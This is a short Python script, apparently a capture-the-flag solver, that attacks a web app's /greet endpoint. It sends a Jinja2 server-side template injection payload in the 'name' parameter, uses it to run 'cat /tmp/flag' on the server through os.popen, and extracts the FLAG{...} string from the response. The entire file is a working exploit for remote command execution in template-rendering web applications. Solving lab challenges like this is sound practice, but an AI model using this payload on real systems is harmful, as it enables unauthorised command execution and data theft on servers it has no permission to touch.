import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
p = "{{ cycler.__init__.__globals__.os.popen('cat /tmp/flag').read() }}"
body = urllib.request.urlopen(base + '/greet?name=' + urllib.parse.quote(p)).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
print(m.group(0) if m else body); sys.exit(0 if m else 1)
